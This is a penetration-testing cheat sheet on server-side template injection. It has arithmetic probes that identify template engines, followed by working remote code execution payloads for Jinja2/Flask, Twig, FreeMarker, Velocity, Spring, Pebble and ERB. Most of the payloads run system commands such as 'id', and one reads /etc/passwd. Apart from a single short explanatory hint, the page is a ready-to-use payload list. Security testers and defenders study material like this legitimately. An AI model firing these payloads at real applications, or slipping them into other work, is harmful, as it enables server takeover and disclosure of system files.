---
title: "SSTI Cheat Sheet: Template Engine Detection and Payloads"
description: >-
  Server-side template injection probes for detecting template engines and testing Jinja2, Twig, FreeMarker, Velocity and ERB execution paths.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# SSTI

## SSTI — Engine Detection & Template Context

{% hint style="info" %}
**What is SSTI?**

Server-Side Template Injection occurs when input is compiled as template source rather than passed as a template variable. Arithmetic probes help distinguish expression evaluation from plain reflection, but several engines share delimiters. Confirm the engine and its context before using engine-specific attributes, methods, or extensions.
{% endhint %}

<details open>

<summary>Detection</summary>

{% code title="Jinja2 / Twig / Pebble — expect 49" overflow="wrap" %}
```text
{{7*7}}
```
{% endcode %}

{% code title="FreeMarker / Mako — expect 49" overflow="wrap" %}
```text
${7*7}
```
{% endcode %}

{% code title="ERB (Ruby) — expect 49" overflow="wrap" %}
```text
<%= 7*7 %>
```
{% endcode %}

{% code title="Generic expression test" overflow="wrap" %}
```text
#{7*7}
```
{% endcode %}

{% code title="Velocity — expect 49" overflow="wrap" %}
```text
#set($x=7*7)$x
```
{% endcode %}

{% code title="Jinja2 vs Twig (Jinja2: 7777777, Twig: 49)" overflow="wrap" %}
```text
{{7*'7'}}
```
{% endcode %}

{% code title="Twig — dump application object" overflow="wrap" %}
```text
{{dump(app)}}
```
{% endcode %}

{% code title="Jinja2/Flask — dump config" overflow="wrap" %}
```text
{{config}}
```
{% endcode %}

{% code title="Spring Expression Language (SpEL)" overflow="wrap" %}
```text
${T(java.lang.Runtime)}
```
{% endcode %}

{% code title="Thymeleaf — expect 49" overflow="wrap" %}
```text
*{7*7}
```
{% endcode %}

</details>

<details open>

<summary>Jinja2 / Flask RCE</summary>

{% code title="RCE via config globals" overflow="wrap" %}
```text
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```
{% endcode %}

{% code title="List all subclasses" overflow="wrap" %}
```text
{{''.__class__.__mro__[1].__subclasses__()}}
```
{% endcode %}

{% code title="Popen via subclass index X" overflow="wrap" %}
```text
{{''.__class__.__mro__[1].__subclasses__()[X]('id',shell=True,stdout=-1).communicate()}}
```
{% endcode %}

{% code title="RCE via request object" overflow="wrap" %}
```text
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```
{% endcode %}

{% code title="RCE via cycler object" overflow="wrap" %}
```text
{{cycler.__init__.__globals__.os.popen('id').read()}}
```
{% endcode %}

{% code title="RCE via lipsum" overflow="wrap" %}
```text
{{lipsum.__globals__.os.popen('id').read()}}
```
{% endcode %}

</details>

<details open>

<summary>Twig RCE</summary>

{% code title="RCE via filter function" overflow="wrap" %}
```text
{{['id']|filter('system')}}
```
{% endcode %}

{% code title="RCE via map function" overflow="wrap" %}
```text
{{['id']|map('system')}}
```
{% endcode %}

{% code title="Twig &lt; 1.20 registerCallback RCE" overflow="wrap" %}
```text
{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
```
{% endcode %}

{% code title="Direct string filter RCE" overflow="wrap" %}
```text
{{'id'|filter('system')}}
```
{% endcode %}

</details>

<details open>

<summary>FreeMarker / Velocity / Java</summary>

{% code title="FreeMarker" overflow="wrap" %}
```text
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```
{% endcode %}

{% code title="Spring" overflow="wrap" %}
```text
${T(java.lang.Runtime).getRuntime().exec("id")}
```
{% endcode %}

{% code title="Velocity" overflow="wrap" %}
```text
#set($rt=$x.class.forName("java.lang.Runtime"))#set($ex=$rt.getRuntime().exec("id"))
```
{% endcode %}

{% code title="Pebble" overflow="wrap" %}
```text
${product.getClass().forName("java.lang.Runtime").getRuntime().exec("id")}
```
{% endcode %}

</details>

<details open>

<summary>ERB / Ruby</summary>

{% code title="Backtick command execution" overflow="wrap" %}
```text
<%= `id` %>
```
{% endcode %}

{% code title="System call" overflow="wrap" %}
```text
<%= system("id") %>
```
{% endcode %}

{% code title="IO.popen execution" overflow="wrap" %}
```text
<%= IO.popen("id").read %>
```
{% endcode %}

{% code title="Read file" overflow="wrap" %}
```text
<%= File.read("/etc/passwd") %>
```
{% endcode %}

{% code title="List directory" overflow="wrap" %}
```text
<%= Dir.entries("/") %>
```
{% endcode %}

</details>
